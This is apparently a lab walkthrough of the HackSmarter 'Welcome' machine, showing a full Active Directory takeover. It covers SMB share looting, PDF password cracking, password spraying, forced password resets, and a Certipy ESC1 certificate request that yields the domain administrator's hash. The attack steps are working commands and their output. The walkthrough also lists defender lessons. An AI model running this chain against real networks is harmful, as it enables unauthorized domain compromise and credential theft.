# Welcome

*Published: January 2026 | HackSmarter Labs*

> [!NOTE]
> - **Platform:** HackSmarter Labs
> - **Difficulty:** Easy
> - **OS:** Windows Server 2022
> - **Key Topics:** Active Directory, BloodHound, ADCS ESC1, Password Spraying, PDF Cracking

### Overview

This machine involves compromising a Windows Active Directory environment through a chain of attacks: credential validation, SMB share enumeration, PDF password cracking, password spraying, and ultimately exploiting an ESC1 vulnerable certificate template to obtain Domain Admin privileges.

## Reconnaissance

### Step 1: Validating Initial Credentials

I started by validating the provided credentials against LDAP:

```bash
$ nxc ldap 10.1.159.7 -u e.hills -p 'Il0vemyj0b2025!'
```

```text
LDAP        10.1.159.7      389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:WELCOME.local) (signing:None) (channel binding:Never)
LDAP        10.1.159.7      389    DC01             [+] WELCOME.local\e.hills:Il0vemyj0b2025!
```

The credentials are valid. Next, I generated a hosts file for easier targeting:

```bash
$ nxc smb 10.1.159.7 -u e.hills -p 'Il0vemyj0b2025!' --generate-hosts-file host_file
```

```text
SMB         10.1.159.7      445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.159.7      445    DC01             [+] WELCOME.local\e.hills:Il0vemyj0b2025!
```

Contents of the generated hosts file:

```text
10.1.159.7     DC01.WELCOME.local WELCOME.local DC01
```

### Step 2: BloodHound Collection

I collected domain data for BloodHound analysis:

```bash
$ nxc ldap 10.1.159.7 -u e.hills -p 'Il0vemyj0b2025!' --bloodhound --collection All --dns-server 10.1.159.7
```

```text
LDAP        10.1.159.7      389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:WELCOME.local) (signing:None) (channel binding:Never)
LDAP        10.1.159.7      389    DC01             [+] WELCOME.local\e.hills:Il0vemyj0b2025!
LDAP        10.1.159.7      389    DC01             Resolved collection methods: rdp, acl, objectprops, dcom, localadmin, session, adcs, group, psremote, container, trusts
LDAP        10.1.159.7      389    DC01             Done in 0M 27S
LDAP        10.1.159.7      389    DC01             Collecting ADCS data (CertiHound)...
LDAP        10.1.159.7      389    DC01             Found 34 certificate templates
LDAP        10.1.159.7      389    DC01             Found 1 Enterprise CA
LDAP        10.1.159.7      389    DC01             Compressing output into /home/kali/.nxc/logs/DC01_10.1.159.7_2026-01-04_082945_bloodhound.zip
```

> [!TIP]
> **What is BloodHound?**
>
> BloodHound is an Active Directory reconnaissance tool that maps relationships between AD objects (users, groups, computers) and identifies attack paths to high-value targets like Domain Admins. It collects data via LDAP queries and visualizes privilege escalation routes.

## Attack Path Analysis

After importing the data into BloodHound, I identified a clear attack path to Domain Admin.

### Step 3: ESC1 Vulnerability on Welcome-Template

BloodHound revealed that `SVC_CA` has enrollment rights on the `Welcome-Template` certificate template, which is vulnerable to ESC1.

![BloodHound showing SVC_CA has enrollment rights on ESC1 vulnerable certificate template](../assets/welcome/bloodhound-esc1-enrollment.png)

> [!TIP]
> **What is ESC1?**
>
> ESC1 (Escalation Scenario 1) is an ADCS misconfiguration where a certificate template allows a low-privileged user to request a certificate for any other user (including Domain Admins) by specifying an arbitrary Subject Alternative Name (SAN). This happens when the template has "Supply in Request" enabled for the SAN field and also allows client authentication.

### Step 4: Pathway to SVC_CA

Examining the inbound object controls on `SVC_CA`, I discovered that `I.PARK` has the `ForceChangePassword` privilege over this account.

![BloodHound showing I.PARK can force change password on SVC_CA](../assets/welcome/bloodhound-forcechangepassword.png)

> [!TIP]
> **What is ForceChangePassword?**
>
> ForceChangePassword is an AD permission that allows the holder to reset another user's password without knowing the current password. Unlike a standard password reset, this does not require admin privileges on the domain controller.

> [!IMPORTANT]
> **Conclusion:** The high-value target is `I.PARK`. Compromising this account will allow me to take over `SVC_CA` and exploit the ESC1 vulnerability.

## Exploitation

### Step 5: SMB Share Enumeration

I enumerated accessible SMB shares with the `e.hills` account:

```bash
$ nxc smb 10.1.159.7 -u e.hills -p 'Il0vemyj0b2025!' --shares
```

```text
SMB         10.1.159.7      445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.159.7      445    DC01             [+] WELCOME.local\e.hills:Il0vemyj0b2025!
SMB         10.1.159.7      445    DC01             [*] Enumerated shares
SMB         10.1.159.7      445    DC01             Share           Permissions     Remark
SMB         10.1.159.7      445    DC01             -----           -----------     ------
SMB         10.1.159.7      445    DC01             ADMIN$                          Remote Admin
SMB         10.1.159.7      445    DC01             C$                              Default share
SMB         10.1.159.7      445    DC01             Human Resources READ
SMB         10.1.159.7      445    DC01             IPC$            READ            Remote IPC
SMB         10.1.159.7      445    DC01             NETLOGON        READ            Logon server share
SMB         10.1.159.7      445    DC01             SYSVOL          READ            Logon server share
```

The `Human Resources` share looks interesting. I connected and downloaded all files:

```bash
$ smbclient "//10.1.159.7/Human Resources" -U 'e.hills%[REDACTED]'
```

```text
smb: \> dir
  .                                   D        0  Sat Sep 13 19:20:17 2025
  ..                                  D        0  Sat Sep 13 16:11:19 2025
  Welcome 2025 Holiday Schedule.pdf      A    84715  Sat Sep 13 18:18:12 2025
  Welcome Benefits.pdf                A    81466  Sat Sep 13 18:18:12 2025
  Welcome Handbook Excerpts.pdf       A    82644  Sat Sep 13 18:18:12 2025
  Welcome Performance Review Guide.pdf      A    79823  Sat Sep 13 18:18:12 2025
  Welcome Start Guide.pdf             A    89511  Sat Sep 13 18:18:12 2025
```

```text
smb: \> prompt OFF
smb: \> mget *
```

### Step 6: Cracking the Password-Protected PDF

I noticed one of the PDFs was password-protected:

```bash
$ qpdf --show-encryption "Welcome Start Guide.pdf"
```

```text
Incorrect password supplied
R = 4
P = -1060
User password =
extract for accessibility: allowed
extract for any purpose: allowed
print low resolution: allowed
print high resolution: allowed
modify document assembly: not allowed
modify forms: allowed
modify annotations: not allowed
modify other: allowed
modify anything: not allowed
stream encryption method: AESv2
string encryption method: AESv2
file encryption method: AESv2
```

I extracted the hash and cracked it with John the Ripper:

```bash
$ pdf2john "Welcome Start Guide.pdf" > pdf_hash
$ john --wordlist=/usr/share/wordlists/rockyou.txt pdf_hash
```

```text
Using default input encoding: UTF-8
Loaded 1 password hash (PDF [MD5 SHA2 RC4/AES 32/64])
Cost 1 (revision) is 4 for all loaded hashes
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
[REDACTED]   (Welcome Start Guide.pdf)
1g 0:00:00:03 DONE (2026-01-04 09:16) 0.2604g/s 241800p/s 241800c/s 241800C/s humphrey06..huitar
Session completed.
```

### Step 7: Extracting Credentials from the PDF

Opening the PDF with the cracked password revealed an HR onboarding document containing a default password for new employees:

![Welcome Start Guide PDF showing default password](../assets/welcome/pdf-default-password.png)

The document reveals:

- Temporary/default password: `[REDACTED]`
- New employees should change this password on first login

### Step 8: Password Spraying

> [!TIP]
> **What is Password Spraying?**
>
> Password spraying is an attack technique where a single password (or small set of passwords) is tried against many user accounts. Unlike brute-forcing one account with many passwords, this approach avoids account lockouts while still testing common or leaked credentials across an organization.

I created a list of domain users and sprayed the default password across the network:

```bash
$ nxc smb 10.1.159.7 -u users_spray -p '[REDACTED]'
```

![Password spray results showing a.harris with valid credentials](../assets/welcome/password-spray-results.png)

### Step 9: Exploiting Group Permissions

While `a.harris` was not the user I was hoping for (I wanted `i.park`), BloodHound showed that `a.harris` is a member of the `HR` group, which has `GenericAll` privileges over `i.park`:

![BloodHound showing HR group has GenericAll over i.park](../assets/welcome/bloodhound-genericall.png)

> [!TIP]
> **What is GenericAll?**
>
> GenericAll is an AD permission that grants full control over an object. When applied to a user account, it allows the holder to reset the target's password, modify group memberships, and perform other privileged operations without knowing the current password.

### Step 10: Password Chain Attack

**Step 1:** Using `a.harris` to change `i.park`'s password:

```bash
$ net rpc password "i.park" 'Zerotrace123!' -U "WELCOME.local/a.harris%[REDACTED]" -S "DC01.WELCOME.local"
$ nxc smb 10.1.159.7 -u i.park -p 'Zerotrace123!'
```

```text
SMB         10.1.159.7      445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.159.7      445    DC01             [+] WELCOME.local\i.park:[REDACTED]
```

**Step 2:** Using `i.park` to change `SVC_CA`'s password:

```bash
$ net rpc password "SVC_CA" 'Zerotrace123!' -U "WELCOME.local/i.park%[REDACTED]" -S "DC01.WELCOME.local"
$ nxc smb 10.1.159.7 -u SVC_CA -p 'Zerotrace123!'
```

```text
SMB         10.1.159.7      445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.159.7      445    DC01             [+] WELCOME.local\SVC_CA:[REDACTED]
```

## Privilege Escalation - ESC1 Certificate Attack

### Step 11: Requesting Administrator Certificate

With control of `SVC_CA`, I exploited the ESC1 vulnerability to request a certificate as the Domain Administrator:

```bash
$ certipy req -u 'SVC_CA@WELCOME.local' -p '[REDACTED]' -dc-ip 10.1.159.7 -target 'DC01.WELCOME.local' -ca 'WELCOME-CA' -template 'Welcome-Template' -upn 'administrator@WELCOME.local' -debug
```

```text
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[+] DC host (-dc-host) not specified. Using domain as DC host
[+] Nameserver: '10.1.159.7'
[+] DC IP: '10.1.159.7'
[+] DC Host: 'WELCOME.LOCAL'
[+] Target IP: None
[+] Remote Name: 'DC01.WELCOME.local'
[+] Domain: 'WELCOME.LOCAL'
[+] Username: 'SVC_CA'
[+] Trying to resolve 'DC01.WELCOME.local' at '10.1.159.7'
[+] Generating RSA key
[*] Requesting certificate via RPC
[+] Trying to connect to endpoint: ncacn_np:10.1.159.7[\pipe\cert]
[+] Connected to endpoint: ncacn_np:10.1.159.7[\pipe\cert]
[*] Request ID is 21
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@WELCOME.local'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
[+] Attempting to write data to 'administrator.pfx'
[+] Data written to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

> [!TIP]
> **What is Certipy?**
>
> Certipy is a Python tool for enumerating and exploiting Active Directory Certificate Services (AD CS). It can identify vulnerable certificate templates, request certificates, and use them for authentication via PKINIT.

### Step 12: Authenticating with the Certificate

Using the obtained certificate to authenticate and retrieve the Administrator's NT hash:

```bash
$ certipy auth -pfx administrator.pfx -dc-ip 10.1.159.7
```

```text
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@WELCOME.local'
[*] Using principal: 'administrator@welcome.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@welcome.local': [REDACTED]:[REDACTED]
```

> [!TIP]
> **What is PKINIT?**
>
> PKINIT (Public Key Cryptography for Initial Authentication) is a Kerberos extension that allows authentication using X.509 certificates instead of passwords. When exploiting ADCS vulnerabilities, attackers use PKINIT to obtain a TGT with a forged certificate, then extract the user's NT hash via a technique called UnPAC-the-hash.

## Tools Used

- **NetExec (nxc)** - SMB/LDAP enumeration and authentication testing
- **BloodHound** - AD attack path analysis
- **smbclient** - SMB share access
- **qpdf** - PDF encryption analysis
- **pdf2john / John the Ripper** - PDF password cracking
- **Certipy** - ADCS exploitation

## Attack Chain Summary

```text
e.hills (initial access)
    |
    v
SMB Share "Human Resources" --> Password-protected PDF
    |
    v
PDF Cracking --> Default password "[REDACTED]"
    |
    v
Password Spray --> a.harris compromised
    |
    v
GenericAll (HR Group) --> i.park password reset
    |
    v
ForceChangePassword --> SVC_CA password reset
    |
    v
ESC1 Certificate Template --> Administrator certificate
    |
    v
PKINIT Authentication --> Administrator NT hash
```

## Lessons Learned

### For Defenders

- **Audit certificate templates:** ESC1 vulnerabilities arise from misconfigured templates allowing arbitrary SANs. Disable "Supply in Request" for the SAN field unless absolutely necessary.
- **Review AD permissions:** GenericAll and ForceChangePassword rights should be tightly controlled and regularly audited using BloodHound.
- **Enforce password policies:** Default passwords should be randomized per-user. Never use the same temporary password for all new employees.
- **Protect sensitive documents:** HR documents on file shares should not contain plaintext passwords. Consider secure onboarding portals instead.

### For Pentesters

- Always enumerate SMB shares for sensitive documents early in engagements
- PDF password cracking with common wordlists often yields quick wins
- BloodHound ADCS collection reveals certificate-based attack paths that traditional enumeration misses
- Chaining low-privilege permissions (GenericAll -> ForceChangePassword -> ESC1) can lead to full domain compromise

*Walkthrough by Zerotrace | HackSmarter Labs*
